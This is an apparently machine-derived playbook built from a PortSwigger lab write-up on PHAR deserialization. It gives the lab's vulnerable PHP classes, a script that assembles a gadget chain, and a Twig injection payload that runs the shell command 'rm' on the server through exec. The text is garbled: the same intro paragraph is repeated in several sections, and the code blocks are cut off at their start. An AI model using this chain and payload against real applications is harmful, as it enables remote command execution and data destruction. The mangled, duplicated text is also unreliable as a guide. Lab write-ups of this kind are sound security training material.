# Using PHAR deserialization to deploy a custom gadget chain

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B97180CB27C9EF83`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Insecure-Deserialization/Deserial-10/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-10/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Using PHAR deserialization to deploy a custom gadget chain! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Using PHAR deserialization to deploy a custom gadget chain! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for Using PHAR deserialization to deploy a custom gadget chain and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, file, git

## Phases

### exploitation: Exploitation

Login as user wiener: In here, we can upload an avatar image file. We can try to upload a valid image file: Burp Suite HTTP history: When we clicked the "Upload" button, it'll send a POST request to /my-account/avatar. Let's view our avatar: It reaches /cgi-bin/avatar.php, with GET parameter avatar and it's value is our username. Let's check /cgi-bin: As you can see, it has 3 PHP files: CustomTemplate.php, Blog.php, avatar.php. The first two of them's source code can be view, as it appended a ~

```php
template_file_path = $template_file_path;
    }

    private function isTemplateLocked() {
        return file_exists($this->lockFilePath());
    }

    public function getTemplate() {
        return file_get_contents($this->template_file_path);
    }

    public function saveTemplate($template) {
        if (!isTemplateLocked()) {
            if (file_put_contents($this->lockFilePath(), "") === false) {
                throw new Exception("Could not write to " . $this->lockFilePath());
            }
            if (file_put_contents($this->template_file_path, $template) === false) {
                throw new Exception("Could not write to " . $this->template_file_path);
            }
        }
    }

    function __destruct() {
        // Carlos thought this would be a good idea
        @unlink($this->lockFilePath());
    }

    private function lockFilePath()
    {
        return 'templates/' . $this->template_file_path . '.lock';
    }
}

?>
```

**Expected:** {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}

### exploitation: Exploitation (command 2)

Login as user wiener: In here, we can upload an avatar image file. We can try to upload a valid image file: Burp Suite HTTP history: When we clicked the "Upload" button, it'll send a POST request to /my-account/avatar. Let's view our avatar: It reaches /cgi-bin/avatar.php, with GET parameter avatar and it's value is our username. Let's check /cgi-bin: As you can see, it has 3 PHP files: CustomTemplate.php, Blog.php, avatar.php. The first two of them's source code can be view, as it appended a ~

```php
user = $user;
        $this->desc = $desc;
    }

    public function __toString() {
        return $this->twig->render('index', ['user' => $this->user]);
    }

    public function __wakeup() {
        $loader = new Twig_Loader_Array([
            'index' => $this->desc,
        ]);
        $this->twig = new Twig_Environment($loader);
    }

    public function __sleep() {
        return ["user", "desc"];
    }
}

?>
```

**Expected:** {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}

### exploitation: Exploitation (command 3)

Login as user wiener: In here, we can upload an avatar image file. We can try to upload a valid image file: Burp Suite HTTP history: When we clicked the "Upload" button, it'll send a POST request to /my-account/avatar. Let's view our avatar: It reaches /cgi-bin/avatar.php, with GET parameter avatar and it's value is our username. Let's check /cgi-bin: As you can see, it has 3 PHP files: CustomTemplate.php, Blog.php, avatar.php. The first two of them's source code can be view, as it appended a ~

```php
class CustomTemplate {}
class Blog {}

$object = new CustomTemplate;
$blog = new Blog;

$blog->user = 'any_user_you_want';
$blog->desc = '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}';

$object->template_file_path = $blog;
```

**Expected:** {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Insecure-Deserialization/Deserial-10/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-10/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
